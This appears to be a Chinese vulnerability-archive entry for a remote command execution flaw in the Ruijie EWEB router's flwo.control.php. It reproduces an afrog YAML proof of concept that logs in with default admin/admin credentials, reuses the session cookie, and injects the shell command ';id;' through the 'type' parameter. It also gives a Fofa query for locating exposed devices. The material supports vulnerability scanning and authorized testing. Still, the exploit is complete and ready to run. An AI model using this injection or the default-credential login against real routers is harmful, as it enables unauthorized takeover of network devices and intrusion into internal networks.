---
title: 'ruijie-route-control-rce: 锐捷EWEB路由器 control.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 锐捷
product: ruijie-route-control-rce锐捷EWEB路由器
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-route-control-rce.yaml
biupoc_url: https://poc.biu.life/ti/-NPStGAyAuat-wIz42CmTLMn_9JFICm4MgEjnEyFKy_zIPLPJ5eT-V-KFkdUv1gVEPXzhhg_G70TxkGeMD7JjAPHv-CPMmTbygX0O4PF0WIsDsbRDK9HPkcjQIMt0ERNI8mYTT566oDf
references:
- https://github.com/emadshanab/Goby-POC4/blob/main/%E9%94%90%E6%8D%B7NBR%E8%B7%AF%E7%94%B1%E5%99%A8%20EWEB%E7%BD%91%E7%AE%A1%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://blog.csdn.net/weixin_42277564/article/details/131091907
- https://www.ruijie.com.cn/gy/xw-aqtg-gw/91389
- https://mrxn.net/jswz/ruijieweb-cli-rce.html
- https://cloud.tencent.com/developer/article/2149163
- https://www.modb.pro/db/186842
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20EG%E6%98%93%E7%BD%91%E5%85%B3%20cli.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_35938621/article/details/124182275
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2021-09650.md
- https://mvip.tophant.com/detail/1813475823286620160
- https://cn-sec.com/archives/2784463.html
- https://mrxn.net/jswz/ruijieweb-flow_control_pi-flwo_control_setFlowGroup-type-rce.html
- https://github.com/zan8in/wy876-POC/blob/main/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E7%BD%91%E7%BB%9Cflwo.control.php%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
---

# ruijie-route-control-rce: 锐捷EWEB路由器 control.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-NPStGAyAuat-wIz42CmTLMn_9JFICm4MgEjnEyFKy_zIPLPJ5eT-V-KFkdUv1gVEPXzhhg_G70TxkGeMD7JjAPHv-CPMmTbygX0O4PF0WIsDsbRDK9HPkcjQIMt0ERNI8mYTT566oDf) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ruijie-route-control-rce锐捷EWEB路由器
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

锐捷EWEB路由器 control.php 存在远程命令执行漏洞。攻击者可以通过漏洞执行任意命令从而获取服务器权限，可能导致内网进一步被攻击。Fofa: title="锐捷网络-EWEB网管系统"

## PoC

```yaml
id: ruijie-route-control-rce

info:
  name: 锐捷EWEB路由器 control.php 远程命令执行漏洞
  author: avic123
  severity: critical
  verified: true
  description: |
    锐捷EWEB路由器 control.php 存在远程命令执行漏洞。攻击者可以通过漏洞执行任意命令从而获取服务器权限，可能导致内网进一步被攻击。
    Fofa: title="锐捷网络-EWEB网管系统"
  reference:
    - https://cn-sec.com/archives/4353567.html
  tags: ruijie,router,rce
  created: 2025/8/11

rules:
  r0:
    request:
      method: POST
      path: /ddi/server/login.php
      body: username=admin&password=admin?
    expression: response.status == 200 && response.headers['set-cookie'].icontains("ruijieid")
    output:
      search: '"Set-Cookie: (?P<cookie>.*?);".bsubmatch(response.raw_header)'
      cookie: search["cookie"]

  r1:
    request:
      method: POST
      path: /flow_control_pi/flwo.control.php?a=getFlowGroup
      headers:
        Cookie: "{{cookie}}"
      body: type=;id;
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_ruijie-route-control-rce-锐捷eweb路由器-control-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_ruijie-route-control-rce-锐捷eweb路由器-control-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/ruijie-route-control-rce.yaml
- https://github.com/emadshanab/Goby-POC4/blob/main/%E9%94%90%E6%8D%B7NBR%E8%B7%AF%E7%94%B1%E5%99%A8%20EWEB%E7%BD%91%E7%AE%A1%E7%B3%BB%E7%BB%9F%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://blog.csdn.net/weixin_42277564/article/details/131091907
- https://www.ruijie.com.cn/gy/xw-aqtg-gw/91389
- https://mrxn.net/jswz/ruijieweb-cli-rce.html
- https://cloud.tencent.com/developer/article/2149163
- https://www.modb.pro/db/186842
- https://peiqi.wgpsec.org/wiki/iot/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%20EG%E6%98%93%E7%BD%91%E5%85%B3%20cli.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://blog.csdn.net/qq_35938621/article/details/124182275
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E9%94%90%E6%8D%B7-NBR%E8%B7%AF%E7%94%B1%E5%99%A8-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E-CNVD-2021-09650.md
- https://mvip.tophant.com/detail/1813475823286620160
- https://cn-sec.com/archives/2784463.html
- https://mrxn.net/jswz/ruijieweb-flow_control_pi-flwo_control_setFlowGroup-type-rce.html
- https://github.com/zan8in/wy876-POC/blob/main/%E9%94%90%E6%8D%B7/%E9%94%90%E6%8D%B7%E7%BD%91%E7%BB%9Cflwo.control.php%E5%AD%98%E5%9C%A8RCE%E6%BC%8F%E6%B4%9E.md
